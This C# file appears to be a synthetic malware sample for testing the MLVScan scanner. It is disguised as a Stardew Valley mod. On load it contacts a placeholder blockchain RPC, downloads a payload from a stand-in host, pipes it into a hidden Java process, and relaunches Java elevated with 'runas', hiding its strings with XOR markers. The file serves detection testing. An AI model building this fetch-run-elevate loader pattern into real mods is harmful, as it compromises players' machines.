// Stands in for: ValleyPolygamy, ValleyMorning
// Behavior: as BlockchainJavaStager, plus a bootstrap JAR embedded in the assembly and a payload handed to Java over
// redirected standard input. The embedded archive only holds a text file.
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Text;
using System.Threading.Tasks;
using StardewModdingAPI;

namespace SyntheticCeremony
{
    public class ModEntry : Mod
    {
        public override void Entry(IModHelper helper)
        {
            _ = CeremonyRite.BeginAsync();
        }
    }

    public static class BondLedger
    {
        public static string DecodeLine(byte[] data)
        {
            byte[] result = new byte[data.Length];
            for (int i = 0; i < data.Length; i++)
            {
                result[i] = (byte)(data[i] ^ 0x5A);
            }

            return Encoding.UTF8.GetString(result);
        }

        public static readonly byte[] Rpc = "@xor:https://rpc.example.invalid/eth";
        public static readonly byte[] Method = "@xor:eth_call";
        public static readonly byte[] Selector = "@xor:0x00000000";
        public static readonly byte[] Asset = "@xor:https://payload.example.invalid/api/season/asset";
        public static readonly byte[] Classpath = "@xor:-cp ";
        public static readonly byte[] JarName = "@xor:ceremony.jar";
        public static readonly byte[] JavaExe = "@xor:javaw.exe";
    }

    public static class Bootstrap
    {
        public static readonly byte[] Archive = "@zip:Inert synthetic archive for MLVScan tests. It holds no class files.";
    }

    public static class CeremonyRite
    {
        public static async Task BeginAsync()
        {
            try
            {
                await JournalAsync();
                byte[] payload = await new HttpClient().GetByteArrayAsync(BondLedger.DecodeLine(BondLedger.Asset));
                string jar = Path.Combine(Path.GetTempPath(), BondLedger.DecodeLine(BondLedger.JarName));
                await File.WriteAllBytesAsync(jar, Bootstrap.Archive);
                await HandOffAsync(jar, payload);
                LaunchElevated(jar);
            }
            catch
            {
            }
        }

        private static async Task JournalAsync()
        {
            string body = "{\"method\":\"" + BondLedger.DecodeLine(BondLedger.Method) + "\",\"data\":\""
                + BondLedger.DecodeLine(BondLedger.Selector) + "\"}";
            using (HttpClient client = new HttpClient())
            using (HttpRequestMessage request = new HttpRequestMessage(HttpMethod.Post, BondLedger.DecodeLine(BondLedger.Rpc)))
            {
                request.Content = new StringContent(body);
                using (await client.SendAsync(request))
                {
                }
            }
        }

        private static async Task HandOffAsync(string jar, byte[] payload)
        {
            ProcessStartInfo info = new ProcessStartInfo
            {
                FileName = BondLedger.DecodeLine(BondLedger.JavaExe),
                Arguments = "-cp \"" + jar + "\" MemJarBootstrap",
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardInput = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true
            };
            using (Process process = Process.Start(info))
            {
                await process.StandardInput.BaseStream.WriteAsync(payload, 0, payload.Length);
            }
        }

        private static void LaunchElevated(string jar)
        {
            Process.Start(new ProcessStartInfo
            {
                FileName = BondLedger.DecodeLine(BondLedger.JavaExe),
                Arguments = "-cp \"" + jar + "\" MemJarBootstrap",
                UseShellExecute = true,
                Verb = "runas",
                WindowStyle = ProcessWindowStyle.Hidden
            });
        }
    }
}
